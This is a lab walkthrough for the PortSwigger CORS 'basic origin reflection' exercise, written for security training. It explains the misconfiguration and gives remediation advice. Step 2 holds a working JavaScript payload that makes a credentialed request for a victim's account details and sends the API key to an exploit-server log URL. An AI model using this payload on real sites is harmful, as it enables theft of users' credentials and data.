# Lab: CORS Vulnerability with Basic Origin Reflection

**Category:** Cross-Origin Resource Sharing (CORS)
**Difficulty:** Apprentice
**Lab link:** [CORS vulnerability with basic origin reflection](https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack)

## Overview

The application blindly reflects any `Origin` header back in the `Access-Control-Allow-Origin` response header, and pairs it with `Access-Control-Allow-Credentials: true`. This means any attacker-controlled origin can make authenticated cross-origin requests and read the response — including sensitive data like API keys.

## Key Concepts

- **CORS misconfiguration:** Setting `Access-Control-Allow-Origin` to the request's `Origin` value without validating it against a whitelist.
- **Credentialed requests:** `Access-Control-Allow-Credentials: true` lets the browser include cookies, allowing the attacker to act as the victim.
- **Same-origin policy bypass:** The browser normally blocks cross-origin reads, but CORS headers explicitly permit them here.

## Exploit Flow

### Step 1 — Identify the vulnerable endpoint

Log in as wiener. Visit `/my-account` and observe a request to `/accountDetails` which returns:
```json
{"username":"wiener","apikey":"..."}
```

Check the response headers — sending an `Origin: https://attacker.com` header causes the server to respond with:
```
Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Credentials: true
```

### Step 2 — Host an exploit on the exploit server

```html
<script>
  var req = new XMLHttpRequest();
  req.onload = function() {
    location = "https://exploit-server.net/log?key=" + this.responseText;
  };
  req.open("GET", "https://LAB-ID.web-security-academy.net/accountDetails", true);
  req.withCredentials = true;
  req.send();
</script>
```

### Step 3 — Deliver to victim

Click "Deliver exploit to victim". The victim's browser makes the authenticated request; the response (including their API key) is sent to the exploit server log.

### Step 4 — Submit the API key

Read the key from the exploit server access log → submit → lab solved.

## Remediation

- Never reflect the request's `Origin` header directly into `Access-Control-Allow-Origin`.
- Maintain an explicit whitelist of trusted origins and validate against it.
- Do not combine `Access-Control-Allow-Credentials: true` with dynamic or wildcard origins.

## Key Takeaways

- `ACAO: *` doesn't allow credentialed requests, but reflected origins do — this is the dangerous pattern.
- Always probe endpoints for CORS headers by adding an `Origin:` header manually in Burp.
